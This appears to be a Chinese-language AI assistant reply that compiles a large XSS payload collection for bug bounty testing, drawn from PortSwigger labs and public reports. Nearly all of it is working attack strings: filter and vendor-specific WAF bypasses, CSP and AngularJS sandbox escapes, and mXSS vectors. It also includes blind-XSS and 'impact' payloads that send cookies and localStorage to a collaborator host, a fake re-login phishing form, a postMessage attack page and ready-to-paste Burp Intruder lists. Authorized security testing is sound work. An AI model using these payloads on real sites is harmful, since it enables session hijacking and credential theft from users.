以下是整合 PortSwigger 官方实验/Cheat Sheet 与真实 Bug Bounty / HackerOne 披露的 XSS Payload 全集，沿用你之前 SSRF 列表的纯文本分组格式。所有 `COLLABORATOR_DOMAIN`、`your.xss.ht` 均需替换为你自己的 OAST 域名。

---

## 1. 基础经典 Payload（无过滤 / 基线探测）

```html
<script>alert(1)</script>
<script>alert(document.domain)</script>
<script>alert(document.cookie)</script>
<img src=x onerror=alert(1)>
<img src=1 onerror=alert(1)>
<svg onload=alert(1)>
<svg/onload=alert(1)>
<body onload=alert(1)>
<details open ontoggle=alert(1)>
<input autofocus onfocus=alert(1)>
<a href="javascript:alert(1)">click</a>
<iframe src="javascript:alert(1)">
<object data="javascript:alert(1)">
<embed src="javascript:alert(1)">
<video><source onerror=alert(1)>
<audio src/onerror=alert(1)>
```

来源：PayloadsAllTheThings 基础载荷、PortSwigger Cheat Sheet 事件处理器分类。


## 2. 无括号 / 无空格 / 无 alert 变体（长度与关键字绕过）

```html
alert`1`
alert`document.domain`
onerror=alert;throw 1
<img src=x onerror=alert;throw 1>
<img src=x onerror=eval('ale'+'rt(1)')>
<img src=x onerror=window['al'+'ert'](1)>
<img src=x onerror=top['al'+'ert'](1)>
<img src=x onerror=self['al'+'ert'](1)>
<img src=x onerror=parent['al'+'ert'](1)>
<img src=x onerror=this['al'+'ert'](1)>
<img src=x onerror=globalThis['al'+'ert'](1)>
<svg/onload=alert&lpar;1&rpar;>
<svg/onload=alert&#40;1&#41;>
<img src=x onerror=confirm(1)>
<img src=x onerror=prompt(1)>
<img src=x onerror=print()>
<q oncut=alert``
"oncut=alert``
<q oncut=eval(name)
```

最后三行来自 PortSwigger “Impossible Labs” 的长度极限挑战：`<q oncut=alert`` 在 16 字符内执行，`<q oncut=eval(name)` 在 19 字符内执行任意代码。


## 3. 属性上下文逃逸（Attribute Breakout）

```html
" onmouseover="alert(1)
' onmouseover='alert(1)
" autofocus onfocus="alert(1)
" onfocus="alert(1)" autofocus="
" onblur="alert(1)" autofocus="
"><script>alert(1)</script>
'><script>alert(1)</script>
"><img src=x onerror=alert(1)>
'><img src=x onerror=alert(1)>
"><svg onload=alert(1)>
" onpointerover="alert(1)
" onpointerenter="alert(1)
" onanimationstart="alert(1)
```

PortSwigger Lab “Reflected XSS into attribute with angle brackets HTML-encoded” 的官方解为 `"onmouseover="alert(1)`——当 `<`、`>` 被编码而引号保留时，这是最直接的逃逸路径。


## 4. 标签闭合 / 选择器逃逸（DOM XSS — select / document.write）

```html
"></select><img src=1 onerror=alert(1)>
"></select><svg onload=alert(1)>
</select><img src=1 onerror=alert(1)>
</textarea><script>alert(1)</script>
</textarea><img src=x onerror=alert(1)>
</title><script>alert(1)</script>
</style><script>alert(1)</script>
</xmp><script>alert(1)</script>
</noscript><script>alert(1)</script>
<><img src=1 onerror=alert(1)>
```

`"></select><img src=1 onerror=alert(1)>` 是 PortSwigger Lab “DOM XSS in document.write sink using source location.search inside a select element” 的官方 payload；`<><img src=1 onerror=alert(1)>` 用于 “Stored DOM XSS” 中 `replace()` 仅替换首次出现的场景。


## 5. 模板字面量 / JavaScript 字符串上下文

```javascript
${alert(1)}
${alert(document.domain)}
`${alert(1)}`
';alert(1)//
";alert(1)//
\';alert(1)//
\";alert(1)//
</script><script>alert(1)</script>
</script><img src=x onerror=alert(1)>
</script><svg onload=alert(1)>
```

PortSwigger Lab “Reflected XSS into a template literal” 的官方 payload 是 `${alert(1)}`：角度括号、单双引号、反斜杠和反引号均被转义，但 `${}` 仍然求值。


## 6. HTML 实体 / Unicode / 编码绕过

```html
<img src=x onerror=&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>
<img src=x onerror=\u0061lert(1)>
<img src=x onerror=\u{61}lert(1)>
<img src=x onerror=eval(atob('YWxlcnQoMSk='))>
<img src=x onerror=eval(String.fromCharCode(97,108,101,114,116,40,49,41))>
<object/data="jav&#x61;sc&#x72;ipt&#x3a;al&#x65;rt&#x28;23&#x29;">
<svg><script href=data:,alert(1) /></svg>
<script src="data:,alert(1)"></script>
```

HTML 实体编码的 `jav&#x61;sc&#x72;ipt` 技巧来自 PayloadsAllTheThings；`eval(atob(...))` 是 Bug Bounty 中最常用的 base64 解码执行方式之一。


## 7. 大小写 / 关键字拆分 / 标签混淆

```html
<ScRiPt>alert(1)</sCrIpT>
<IMG SRC=x OnErRoR=alert(1)>
<svg OnLoAd=alert(1)>
<scr<script>ipt>alert(1)</scr</script>ipt>
<scr<script>ipt>alert(1)</script>
<img/src=x/onerror=alert(1)>
<svg/onload=alert(1)>
<img src=x onerror=alert(1)>
<img	src=x	onerror=alert(1)>
<img
src=x
onerror=alert(1)>
```

大小写变体和关键字拆分（`<scr<script>ipt>`）利用的是过滤器只剥离一次 `<script>` 的缺陷；斜杠、换行、制表符作为属性分隔符同样有效。


## 8. 事件处理器大全（无需用户交互，PortSwigger Cheat Sheet）

```html
<input type=hidden id=x onbeforematch=alert(1) hidden=until-found>
<body onbeforeprint=console.log(1)>
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<video oncanplaythrough=alert(1)><source src="validvideo.mp4" type="video/mp4"></video>
<xss oncontentvisibilityautostatechange=alert(1) style=display:block;content-visibility:auto>
<svg><animate onend=alert(1) attributeName=x dur=1s>
<audio src/onerror=alert(1)>
<a id=x tabindex=1 onfocus=alert(1)></a>
<xss onfocus=alert(1) autofocus tabindex=1>
<a id=x tabindex=1 onfocusin=alert(1)></a>
<body onhashchange="print()">
<body onload=alert(1)>
<audio onloadstart="alert(1)"><source>
<body onmessage=print()>
<body onpagereveal=alert(1)>
<body onpageshow=alert(1)>
<body onpopstate=print()>
<audio controls onprogress=alert(1)><source src=validaudio.mp3 type=audio/mpeg></audio>
<svg><animate onrepeat=alert(1) attributeName=x dur=1s repeatCount=2 />
<body onresize="print()">
<xss onsecuritypolicyviolation=alert(1)>XSS</xss>
```

以上直接来自 PortSwigger XSS Cheat Sheet 的 “Event handlers that do not require user interaction” 分类。


## 9. CSP 绕过专项（Bug Bounty 高频）

```html
<!-- 内联被 unsafe-inline 限制时，用 fetch/XHR 回传 -->
<img src=x onerror="fetch('https://COLLABORATOR_DOMAIN/?d='+btoa(document.cookie))">

<!-- 存在 nonce 反射时，窃取 nonce 后复用 -->
<script nonce="NONCE_FROM_PAGE">alert(1)</script>

<!-- JSONP 白名单端点绕过 script-src -->
<script src="https://allowed-cdn.example/jsonp?callback=alert(1)"></script>

<!-- base-uri 缺失时注入 <base> 劫持相对路径脚本 -->
<base href="https://attacker.example/">
```

CSP 绕过的核心思路不是“绕过 CSP 本身”，而是**寻找白名单内的 JSONP 端点、反射的 nonce、缺失的 `base-uri`，或利用 Angular 模板表达式在 CSP 下仍可求值的特性**。


## 10. AngularJS 沙箱逃逸（CSP 场景下仍有效）

```javascript
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')}}
{{['__proto__']]['x']=constructor.getOwnPropertyDescriptor;...}}
<input autofocus ng-focus="$event.composedPath()|orderBy:'[].constructor.from([1],alert)'">
<input id=x ng-focus="$event.composedPath()|orderBy:'(z=alert)(1)'">
```

AngularJS 1.x 的表达式沙箱在 1.6 之前可被多种方式逃逸；即使 CSP 阻止了内联 `<script>`，`{{...}}` 表达式仍然会被 Angular 编译器求值。


## 11. 盲 XSS（Blind XSS）— Bug Bounty 专用

盲 XSS 的目标不是立即弹窗，而是**在管理员/内部面板中触发并回传上下文**。植入点包括：注册姓名、支持工单、文件上传文件名、User-Agent、订单备注、举报表单。

```html
<!-- 最小 ping-back：先确认上下文是否渲染 -->
<img src=//COLLABORATOR_DOMAIN>

<!-- 回传 cookie + URL + DOM 摘要 -->
<script>
fetch('https://COLLABORATOR_DOMAIN/collect',{
  method:'POST',
  body:JSON.stringify({
    cookie:document.cookie,
    url:location.href,
    ua:navigator.userAgent,
    ls:JSON.stringify(localStorage)
  })
})
</script>

<!-- 盲 XSS 单行版，适合塞进 filename/header -->
<img src=x onerror="fetch('https://COLLABORATOR_DOMAIN/?c='+btoa(document.cookie))">
```

使用 XSS Hunter、Canarytokens 或自建 OAST 监听回调；盲 XSS 可能潜伏数年，直到新的内部工具渲染了旧字段。


## 12. DOM XSS 的 Source → Sink 速查（PortSwigger 方法论）

DOM XSS 的关键是识别 **source（攻击者可控输入）→ sink（危险写入/执行点）** 的流向。

常见 **Sources**：
`location.href`、`location.search`、`location.hash`、`document.URL`、`document.referrer`、`postMessage`、`window.name`

常见 **Sinks**（按危险程度）：
`eval()`、`setTimeout(str)`、`document.write()`、`document.writeln()`、`innerHTML`、`outerHTML`、`insertAdjacentHTML()`、`$.html()` / `$()`（jQuery）、`v-html`（Vue）、`dangerouslySetInnerHTML`（React）

**典型利用组合**：
```
location.search → document.write()  → "></select><img src=1 onerror=alert(1)>
location.search → innerHTML          → <svg onload=alert(1)>
location.search → $(a).attr('href')  → javascript:alert(1)
location.hash   → $(location.hash)   → <img src=x onerror=alert(1)>
```


## 13. Polyglot（单 payload 多上下文覆盖，首轮 fuzz 用）

```text
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```

短版 polyglot：
```text
'"><img src=x onerror=alert(1) />
```

Polyglot 适合**对未知上下文参数做第一轮批量 fuzz**；一旦确认反射位置，应切换到该上下文的专用 payload，而不是继续依赖 polyglot。


## 14. Bug Bounty Impact Payload（用于报告证明危害）

确认 XSS 后，用以下 payload 在报告中展示**真实影响**，而不是只写 `alert(1)`。

**Cookie 外带（会话劫持 PoC）** ：
```html
<script>document.location='https://COLLABORATOR_DOMAIN/?c='+document.cookie</script>
```

**多数据点外带（cookie + URL + localStorage）** ：
```javascript
fetch('https://COLLABORATOR_DOMAIN/collect',{
  method:'POST',
  body:JSON.stringify({
    cookie:document.cookie,
    url:location.href,
    localStorage:JSON.stringify(localStorage)
  })
})
```

**同源 PoC（证明在目标 origin 执行，而非沙箱）** ：
```html
<svg/onload=alert`document.domain`>
```

**凭据捕获（钓鱼表单注入）** ：
```html
<form action="https://COLLABORATOR_DOMAIN/collect" method="POST">
  <input name="user" placeholder="Session expired, re-login">
  <input name="pass" type="password">
  <button>Continue</button>
</form>
```


## 15. 最终 Burp Intruder Payload 清单（可直接粘贴到 Payloads 标签）

将以下各行逐行放入 Intruder 的 Simple list，配合 Grep - Match 规则 `alert\(|document\.domain|COLLABORATOR` 监控反射与执行信号：

```text
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
"><svg onload=alert(1)>
" onmouseover="alert(1)
';alert(1)//
${alert(1)}
javascript:alert(1)
"></select><img src=1 onerror=alert(1)>
<ScRiPt>alert(1)</sCrIpT>
<svg/onload=alert(1)>
<img src=x onerror=eval(atob('YWxlcnQoMSk='))>
<details open ontoggle=alert(1)>
<input autofocus onfocus=alert(1)>
<q oncut=alert``
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
<img src=x onerror="fetch('https://COLLABORATOR_DOMAIN/?c='+btoa(document.cookie))">
<svg/onload=alert`document.domain`>
```
以下是上一份列表的**补充与扩展**，重点覆盖 WAF 特定绕过、CSP 深度绕过、mXSS/DOMPurify 绕过、盲 XSS 实战植入面、文件上传与 HTTP 头 XSS，以及 2026 年较新的技术向量。同样沿用你之前的分组纯文本格式，所有 `COLLABORATOR_DOMAIN` / `YOUR_SERVER` 替换为你自己的 OAST 域名。

---

## 16. WAF 特定绕过 Payload（按产品/厂商）

通用绕过有时会被特定 WAF 的语义规则拦截，以下 payload 针对常见 WAF 的解析差异。

**Cloudflare**
```html
<svg onload=alert(document.cookie)>
<svg/oNLY%3d1/**/On+ONLoaD%3dco\u006efirm%26%23x28%3b%26%23x29%3b>
<Svg Only=1 OnLoad=confirm(atob("Q2xvdWRmbGFyZSBCeXBhc3NLZCA6KQ=="))>
```

**CloudFront**
```html
<details/open/ontoggle=confirm('XSS')>
">%0D%0A%0D%0A<x '="foo"><x foo='><img src=x onerror=javascript:alert(1)//>
```

**ModSecurity**
```html
<svg onload='new Function*["Y000!"].find(al\u0065rt)*'>
```

**Imperva**
```html
<details x=xxxxxxxx 2 Open ontoggle=kaalert(origin)>
```

**通用 WAF 绕过（"alert" 字符串被拦截时的替代执行）** 
```html
<img src=x onerror=top[8680439..toString(30)](1)>
<svg onload="new Function`["Y000!"].find(alert)`">
<img/src=x/onerror=this[location.hash.slice(1)](1)>
```

**`on*` 属性被拦截，但 `javascript:` URL 允许** 
```html
<form><isindex formaction="javascript:confirm(1)">
```


## 17. CSP 深度绕过 Payload（Bug Bounty 高价值）

CSP 绕过不是"绕过 CSP 本身"，而是**利用白名单内的合法资源或配置缺口**。在报告 CSP 绕过之前，务必确认脚本**实际执行**，而不是仅仅看到一个"看起来弱"的 header。

**JSONP 端点劫持（`script-src` 白名单中存在 JSONP 回调端点）** 
```html
<script src="https://allowed-cdn.example/jsonp?callback=alert(1)//"></script>
<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert"></script>
```

**`base-uri` 缺失 → `<base>` 劫持相对路径脚本** 
```html
<base href="https://attacker.example/">
```

**`'unsafe-inline'` 存在时的直接内联** 
```html
<script>alert(1)</script>
```

**Nonce 复用/泄露**：如果页面存在反射的 nonce，直接复用；或通过 CSS 属性暴力枚举 nonce（在允许 `style-src` 且无 `base-uri` 限制时）。
```html
<script nonce="NONCE_FROM_PAGE">alert(1)</script>
```

**`Content-Security-Policy-Report-Only` 未强制**：如果只有 report-only header，普通 XSS 直接可用，无需"绕过"。

**CSP `form-action` 缺口 → 无需 JavaScript 的凭据窃取**：即使 `script-src` 严格，缺失 `form-action` 仍可注入表单外带数据。


## 18. mXSS（Mutation XSS）与 DOMPurify 绕过

mXSS 的核心是**一次解析时安全，二次解析时危险**：sanitizer 检查的是原始解析树，但浏览器在重新序列化/重新解析时（尤其是 `innerHTML` + 特定 wrapper 标签）会重新激活被"净化"的危险 token。

**经典 mXSS wrapper 向量**（已知可触发重新解析的 wrapper：`script`、`xmp`、`iframe`、`noembed`、`noframes`、`noscript`）
```html
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
```

**DOMPurify 绕过方向**（仅适用于存在已知 CVE 的旧版本/错误配置）：
- **`SAFE_FOR_TEMPLATES` 与模板引擎交互**：当调用方使用 `SAFE_FOR_TEMPLATES: true` 保护下游模板引擎时，`{{...}}` 表达式可能在 sanitizer 之后被模板引擎重新求值。
- **`<template>` 内表达式碎片未被合并检查**：DOMPurify 逐个片段检查，但模板引擎在合并后才求值。
- **`ADD_ATTR` + 原型污染链**：通过 `ADD_ATTR` 放行危险属性，配合原型污染绕过 allowlist。

**注意**：mXSS 和 DOMPurify 绕过对版本高度敏感，大多数已知向量已被修复。测试前先确认 DOMPurify 版本和配置（`SAFE_FOR_TEMPLATES`、`ADD_ATTR`、`RETURN_TRUSTED_TYPE` 等），不要把"header 看起来弱"当成 finding。


## 19. 盲 XSS（Blind XSS）实战植入面与回传 Payload

盲 XSS 的价值在于**植入点与执行点分离**：payload 在被注入时可能什么也不发生，直到管理员/内部工具渲染了该字段。高价值植入面远不止评论区。

**高价值植入面清单（按被遗忘程度排序）** ：
- **文件名 / 上传文件名**：在下载列表、详情视图、管理面板中渲染
- **EXIF 元数据**：图片 `Title` / `Author` / `Comment` / `UserComment`
- **SVG 元数据**：`<title>` / `<desc>` / `<metadata>` 内的文本
- **PDF 元数据**：Title / Author / Subject / Keywords
- **Office 文档元数据**：DOCX `core.xml` 的 `dc:creator` / `dc:title`
- **支持工单 / 审计日志**：管理员/审计视图渲染原始输入
- **通知邮件 / 推送通知**：服务端渲染用户输入到 HTML 邮件或推送标题
- **显示名 / 用户名 / 个人简介 / 公司名**：出现在卡片、hover popover、@提及预览中
- **群组/团队/组织名**：侧边栏、面包屑、面包屑 tooltip
- **聊天/评论引用回复**：嵌入渲染上一条消息的原始内容
- **管理模拟视图（"view as user"）** ：超级用户页面重新渲染用户数据

**盲 XSS 最小 ping-back（先确认渲染上下文，再升级 payload）** 
```html
<img src=//COLLABORATOR_DOMAIN>
```

**盲 XSS 全量回传（cookie + URL + localStorage + UA）** 
```javascript
fetch('https://COLLABORATOR_DOMAIN/collect',{
  method:'POST',
  body:JSON.stringify({
    cookie:document.cookie,
    url:location.href,
    ua:navigator.userAgent,
    ls:JSON.stringify(localStorage)
  })
})
```

**盲 XSS 单行版（适合塞进文件名 / HTTP 头）**
```html
<img src=x onerror="fetch('https://COLLABORATOR_DOMAIN/?c='+btoa(document.cookie))">
```

盲 XSS 的 `ping-back` 应作为**侦察步骤**而非最终 payload：先注入 `<img src=//OOB>` 确认哪个渲染上下文会触发，再针对该上下文投放完整的回传 payload。XSS Hunter、Canarytokens、Hookbin 均可作为 OOB 监听器。


## 20. 文件上传 XSS（SVG / HTML / 元数据）

文件上传 XSS 的本质是**上传可执行内容，并通过直链或渲染触发**。最常被忽略的是 SVG 和 HTML 文件。

**SVG 内嵌脚本（Stored XSS 最常见形式）** 
```html
<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script></svg>
```

**SVG 利用 `viewBox` 绕过简单解析器** 
```html
<svg viewBox="0 0 100 100" xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>
```

**HTML 文件上传（当扩展名检查不严格时）**
```html
<html><body><script>alert(document.cookie)</script></body></html>
```

**SVG 元数据内的盲 XSS 植入**
```html
<svg><title><img src=//COLLABORATOR_DOMAIN></title></svg>
```

**关键检查点**：上传后直链是否以 `image/svg+xml` 或 `text/html` 返回；如果以 `Content-Disposition: attachment` 或 `text/plain` 返回，XSS 不会触发。SVG 经过水印/图片处理服务时，如果处理过程剥离 JavaScript 则安全，如果直接落盘则危险。


## 21. HTTP 头 XSS（User-Agent / Referer / X-Forwarded-For）

HTTP 头是**最容易被遗漏的存储型/二阶 XSS 入口**：表单和 URL 参数往往有输入验证，但 `User-Agent`、`Referer`、`X-Forwarded-For` 经常被直接写入日志或管理后台。

**User-Agent 存储型 XSS**（在管理控制台、日志查看器、安全告警面板中渲染）
```html
User-Agent: <img src=x onerror=alert(document.domain)>
```

**Referer 二阶 XSS**（在分析面板、来源统计中渲染）
```html
Referer: <svg onload=alert(1)>
```

**X-Forwarded-For 盲 XSS**
```html
X-Forwarded-For: <img src=//COLLABORATOR_DOMAIN>
```

**测试方法**：发送一个带 canary 的异常 `User-Agent`，然后以管理员身份登录，检查**事件日志、审计日志、安全面板、会话列表、API 调用记录**中是否原样渲染。这类漏洞在 OCS Inventory、YAFNET 等产品中有公开 CVE 先例。


## 22. AngularJS / CSTI 沙箱逃逸（CSP 场景下仍有效）

AngularJS 1.x 的沙箱在 1.6 中被移除，但大量遗留应用仍在使用。即使 CSP 阻止内联 `<script>`，Angular 模板表达式仍会被编译器求值。

**经典沙箱逃逸** 
```javascript
{{constructor.constructor('alert(1)')()}}
{{$eval.constructor('alert(1)')()}}
```

**无字符串沙箱逃逸（PortSwigger Lab 官方 payload）** ：当 `$eval` 不可用且不允许字符串时，通过 `toString()` 构造字符串并覆盖 `String.prototype.charAt` 来打破沙箱。
```text
?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,49,125,32,125,32,125,59,97,108,101,114,116,40,49,41,47,47)=1
```

**AngularJS + CSP 组合绕过**：利用 filter 参数的 colon 语法在 window 作用域调用，绕过 Angular 的 window 检查。

**版本确认**：在控制台执行 `angular.version.full`，1.0–1.5.x 存在沙箱，1.6+ 无沙箱（直接 CSTI 即可）。


## 23. DOM XSS 补充 Sink 与 postMessage 向量

上一份列表已列出核心 sources/sinks，这里补充**容易遗漏的 sink**和 `postMessage` 利用模式。

**补充 Sink** 
```javascript
element.srcdoc = attacker_input
element.setAttribute("onxxx", attacker_input)
location.href = "javascript:..."
location.assign("javascript:...")
location.replace("javascript:...")
window.open("javascript:...")
jQuery: $(), .html(), .append(), .attr("href", ...)
Angular: bypassSecurityTrustHtml()
React: dangerouslySetInnerHTML
```

**postMessage 跨窗口 XSS**：攻击者页面向目标 iframe 发送未校验 `origin` 的 `postMessage`，目标监听器将 `event.data` 写入 `innerHTML` 或 `eval` 时触发。
```html
<iframe id="t" src="https://target.example/"></iframe>
<script>
const frame = document.getElementById("t").contentWindow;
setTimeout(() => {
  frame.postMessage("<img src=x onerror=alert(1)>", "*");
}, 1500);
</script>
```

**Fragment-based XSS**（`#` 后的内容不发送到服务器，完全客户端处理，常被服务端 WAF 遗漏）
```text
https://target.example/search#<img src=x onerror=alert(1)>
https://target.example/page#"><svg onload=alert(1)>
https://target.example/page#foo';alert(1);//
```


## 24. 2026 年较新向量速览（择要）

以下方向在 2025–2026 年的 bug bounty 和研究中出现频率上升，适合作为**补充测试面**，而非首轮必测项。

- **`<selectedcontent>` 元素**：新的 HTML 原语，可能成为 sanitizer 绕过或 DOM XSS 的新载体。
- **SVG sanitizer 批量绕过**：针对特定 SVG 净化实现的规模化 bypass 研究。
- **Trusted Types 绕过**：Trusted Types 覆盖 DOM sinks，但**不覆盖 URL 导航**；`clearConfig()` 后策略残留可被污染。
- **Prototype Pollution → XSS 链**：通过原型污染影响 `innerHTML` / `srcdoc` 等 sink 的配置或行为。
- **DOM Clobbering（2026 进阶）** ：利用命名元素覆盖全局变量，影响脚本逻辑或绕过 sanitizer。
- **XSS → RCE in Electron/Tauri**：桌面应用 WebView 中的 XSS 可能升级为本地代码执行，属于高影响链。
- **Payload 碎片化与重组**：将 payload 拆成多个无害片段，在服务端/客户端重组时恢复危险语义，绕过单次检查。


## 25. Intruder 补充 Payload 清单（直接追加到上一份清单末尾）

将以下各行追加到你之前 Intruder Payloads 列表的末尾，保持相同格式：

```text
<svg/oNLY%3d1/**/On+ONLoaD%3dco\u006efirm%26%23x28%3b%26%23x29%3b>
<details/open/ontoggle=confirm('XSS')>
<img src=x onerror=top[8680439..toString(30)](1)>
<svg onload="new Function`["Y000!"].find(alert)`">
<script src="https://accounts.google.com/o/oauth2/revoke?callback=alert"></script>
<base href="https://attacker.example/">
<noscript><p title="</noscript><img src=x onerror=alert(1)>">
<img src=//COLLABORATOR_DOMAIN>
<svg xmlns="http://www.w3.org/2000/svg"><script>alert(document.domain)</script></svg>
{{constructor.constructor('alert(1)')()}}
frame.postMessage("<img src=x onerror=alert(1)>","*")
https://target.example/search#<img src=x onerror=alert(1)>
```

**Intruder 使用建议**：对每个参数/字段，先投放 `ping-back`（`<img src=//OOB>`）确认反射或存储渲染上下文，再切换对应上下文的专用 payload。对 WAF 保护的端点，优先尝试第 16 节的厂商特定 payload，而不是继续增加通用标签——通用标签往往被语义规则整体拦截。
